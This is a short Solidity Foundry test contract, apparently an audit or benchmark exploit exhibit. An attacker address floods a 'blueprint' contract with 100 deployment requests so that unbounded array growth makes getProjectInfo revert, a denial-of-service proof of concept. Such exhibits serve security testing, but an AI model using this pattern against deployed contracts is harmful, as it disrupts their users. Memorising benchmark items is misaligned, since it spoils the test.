// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9019_L06b1b2_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        string memory base64Proposal = "proposal";
        string memory serverURL = "https://example.com";

        vm.startPrank(attacker);
        for (uint256 i = 0; i < 100; i++) {
            blueprint.createProjectIDAndDeploymentRequest(projectId, base64Proposal, serverURL);
        }
        vm.stopPrank();

        // Claimed harmful outcome: getProjectInfo reverts due to unbounded array growth.
        vm.expectRevert();
        blueprint.getProjectInfo(projectId);
    }
}
